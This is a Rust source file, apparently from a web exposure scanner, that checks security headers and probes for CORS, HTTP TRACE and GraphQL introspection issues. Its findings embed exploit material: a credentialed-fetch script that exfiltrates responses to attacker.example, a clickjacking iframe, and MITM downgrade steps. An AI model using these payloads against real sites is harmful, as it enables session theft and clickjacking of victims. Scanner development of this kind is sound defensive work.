use super::*;

pub struct HeaderCheck;
#[async_trait]
impl ExposureCheck for HeaderCheck {
    async fn run(
        &self,
        context: &CheckContext<'_>,
        transport: &dyn Transport,
    ) -> Vec<CheckFinding> {
        let mut findings = Vec::new();
        let root = context.root;
        let base = format!("{}/", context.base_url.trim_end_matches('/'));

        let hsts = header(&root.headers, "strict-transport-security");
        let csp = header(&root.headers, "content-security-policy");
        let frame = header(&root.headers, "x-frame-options");

        if base.starts_with("https://") && hsts.is_none() {
            findings.push(
                header_finding(
                    Severity::Low,
                    "Missing Strict-Transport-Security",
                    "strict-transport-security",
                    "HSTS header absent on an HTTPS response",
                    &base,
                )
                .out_of_scope("Missing security header"),
            );
        }
        if csp.is_none() {
            findings.push(
                header_finding(
                    Severity::Info,
                    "Missing Content-Security-Policy",
                    "content-security-policy",
                    "CSP header absent",
                    &base,
                )
                .out_of_scope("Missing security header"),
            );
        }
        let csp_has_frame_ancestors = csp
            .map(|value| value.to_ascii_lowercase().contains("frame-ancestors"))
            .unwrap_or(false);
        if frame.is_none() && !csp_has_frame_ancestors {
            findings.push(
                header_finding(
                    Severity::Low,
                    "Missing clickjacking protection",
                    "x-frame-options",
                    "Neither X-Frame-Options nor CSP frame-ancestors is set",
                    &base,
                )
                .out_of_scope("Clickjacking on a non-sensitive page"),
            );
        }
        if let Some(server) = header(&root.headers, "server") {
            let mut finding = header_finding(
                Severity::Info,
                "Server header disclosed",
                "server",
                server,
                &base,
            );
            if context.profile.header_is_edge(server) {
                finding = finding.note();
            } else {
                finding = finding.out_of_scope("Technology fingerprint");
            }
            findings.push(finding);
        }
        if let Some(powered) = header(&root.headers, "x-powered-by") {
            findings.push(
                header_finding(
                    Severity::Info,
                    "X-Powered-By disclosed",
                    "x-powered-by",
                    powered,
                    &base,
                )
                .out_of_scope("Technology fingerprint"),
            );
        }

        if let Some(finding) = cors_probe(context, transport, &base).await {
            findings.push(finding);
        }
        if let Some(finding) = trace_probe(context, transport, &base).await {
            findings.push(finding);
        }
        if let Some(finding) = graphql_probe(context, transport).await {
            findings.push(finding);
        }

        findings
    }
}

async fn cors_probe(
    context: &CheckContext<'_>,
    transport: &dyn Transport,
    base: &str,
) -> Option<CheckFinding> {
    let origin = "https://creed-cors.invalid";
    let mut headers = context.headers.to_vec();
    headers.push(("Origin".to_string(), origin.to_string()));
    let request = FetchRequest {
        method: crate::domain::web::ports::HttpMethod::Get,
        body: None,
        url: base.to_string(),
        timeout: context.timeout,
        max_body: context.max_body,
        headers,
    };
    let response = transport.fetch(&request).await.ok()?;
    let allow_origin = header(&response.headers, "access-control-allow-origin")?;
    let credentials = header(&response.headers, "access-control-allow-credentials")
        .is_some_and(|value| value.eq_ignore_ascii_case("true"));

    let (severity, title) = if credentials && (allow_origin == "*" || allow_origin == origin) {
        (
            Severity::High,
            "CORS allows credentialed cross-origin reads",
        )
    } else if allow_origin == origin {
        (Severity::Medium, "CORS reflects arbitrary origins")
    } else if allow_origin == "*" {
        (Severity::Low, "CORS allows any origin")
    } else {
        return None;
    };

    let finding = CheckFinding {
            kind: FindingKind::Misconfig,
            severity,
            confidence: Confidence::Confirmed,
            title: title.to_string(),
            url: base.to_string(),
            detail: serde_json::json!({
                "check": "cors",
                "allow_origin": allow_origin,
                "allow_credentials": credentials,
            }),
            validation: Some(ValidationResult::confirmed(
                ValidationMethod::Structural,
                "probe origin reflected in CORS response",
            )),
        }
        .with_exploit(
            Exploit::new(
                if credentials {
                    "Any website can read authenticated responses; a victim visiting an attacker page leaks their session data"
                } else {
                    "Any website can read this response cross-origin; useful for enumeration and data scraping"
                },
                Proof::CorsReflected,
            )
            .curl(format!(
                "curl -s -D- -H 'Origin: {origin}' '{}'",
                base.trim_end_matches('/')
            ))
            .poc(format!(
                "<script>fetch('{}',{{credentials:'include'}}).then(r=>r.text()).then(t=>fetch('https://attacker.example/?d='+encodeURIComponent(t)))</script>",
                base.trim_end_matches('/')
            ))
            .steps(&[
                "Host the PoC on a domain you control",
                "A logged-in victim opens it; the browser sends their cookies cross-origin",
                "The response is exfiltrated to your collector",
            ]),
        );
    let finding = if !credentials && allow_origin == "*" {
        finding.note()
    } else {
        finding
    };
    Some(finding)
}

async fn trace_probe(
    context: &CheckContext<'_>,
    transport: &dyn Transport,
    base: &str,
) -> Option<CheckFinding> {
    let request = FetchRequest {
        method: crate::domain::web::ports::HttpMethod::Trace,
        body: None,
        url: base.to_string(),
        timeout: context.timeout,
        max_body: context.max_body,
        headers: context.headers.to_vec(),
    };
    let response = transport.fetch(&request).await.ok()?;
    let body = String::from_utf8_lossy(&response.body);
    if response.status != 200 || !body.contains("TRACE /") {
        return None;
    }

    Some(CheckFinding {
        kind: FindingKind::Misconfig,
        severity: Severity::Medium,
        confidence: Confidence::Confirmed,
        title: "HTTP TRACE is enabled".to_string(),
        url: base.to_string(),
        detail: serde_json::json!({"check": "trace", "status": response.status}),
        validation: Some(ValidationResult::confirmed(
            ValidationMethod::Structural,
            "TRACE echo returned",
        )),
    })
}

const GRAPHQL_PATHS: &[&str] = &["/graphql", "/api/graphql", "/v1/graphql"];

async fn graphql_probe(
    context: &CheckContext<'_>,
    transport: &dyn Transport,
) -> Option<CheckFinding> {
    let body = r#"{"query":"query{__schema{queryType{name}}}"}"#;
    for path in GRAPHQL_PATHS {
        let url = format!("{}{}", context.base_url.trim_end_matches('/'), path);
        let mut headers = context.headers.to_vec();
        headers.push(("Content-Type".to_string(), "application/json".to_string()));
        let request = FetchRequest {
            method: crate::domain::web::ports::HttpMethod::Post,
            body: Some(body.to_string()),
            url: url.clone(),
            timeout: context.timeout,
            max_body: context.max_body,
            headers,
        };
        let Ok(response) = transport.fetch(&request).await else {
            continue;
        };
        if response.status != 200 {
            continue;
        }
        let text = String::from_utf8_lossy(&response.body);
        if !text.contains("\"__schema\"") || !text.contains("queryType") {
            continue;
        }
        return Some(CheckFinding {
            kind: FindingKind::Exposure,
            severity: Severity::Medium,
            confidence: Confidence::Confirmed,
            title: "GraphQL introspection enabled".to_string(),
            url,
            detail: serde_json::json!({"check": "graphql", "path": path}),
            validation: Some(ValidationResult::confirmed(
                ValidationMethod::Structural,
                "introspection query returned __schema",
            )),
        });
    }
    None
}

fn header_finding(
    severity: Severity,
    title: &str,
    header: &str,
    detail: &str,
    base: &str,
) -> CheckFinding {
    let exploit = match header {
        "strict-transport-security" => Exploit::new(
            "Without HSTS a network attacker can downgrade the first request to HTTP and strip TLS",
            Proof::HeaderAbsent {
                header: header.to_string(),
            },
        )
        .steps(&[
            "Place a MITM on the victim's network (rogue Wi-Fi, ARP spoof)",
            "Serve an HTTP 301 to your own TLS endpoint on the first visit",
            "Capture or alter traffic the browser believes is secure",
        ]),
        "content-security-policy" => Exploit::new(
            "Without CSP, any injected script runs unrestricted; a single XSS sink becomes full account takeover",
            Proof::HeaderAbsent {
                header: header.to_string(),
            },
        )
        .steps(&[
            "Find any HTML injection or XSS sink on the page",
            "Inject a script that reads cookies/DOM and exfiltrates it",
        ]),
        "x-frame-options" => Exploit::new(
            "The page can be framed by any site, enabling clickjacking of its buttons and forms",
            Proof::HeaderAbsent {
                header: header.to_string(),
            },
        )
        .poc(format!(
            "<iframe src=\"{}\" style=\"opacity:0;position:absolute;top:0;left:0;width:100%;height:100%\"></iframe>",
            base.trim_end_matches('/')
        ))
        .steps(&[
            "Embed the target in a transparent iframe over a decoy button",
            "Trick the victim into clicking the overlaid action",
        ]),
        _ => Exploit::new(
            "Server fingerprint helps an attacker pick version-specific exploits",
            Proof::HeaderPresent {
                header: header.to_string(),
                value: detail.to_string(),
            },
        )
        .curl(format!("curl -s -D- '{}' | grep -i '{}'", base.trim_end_matches('/'), header)),
    };

    CheckFinding {
        kind: FindingKind::Misconfig,
        severity,
        confidence: Confidence::Confirmed,
        title: title.to_string(),
        url: base.to_string(),
        detail: serde_json::json!({
            "check": "header",
            "header": header,
            "value": detail,
        }),
        validation: Some(ValidationResult::confirmed(
            ValidationMethod::Structural,
            format!("{} response header", header),
        )),
    }
    .with_exploit(exploit)
}
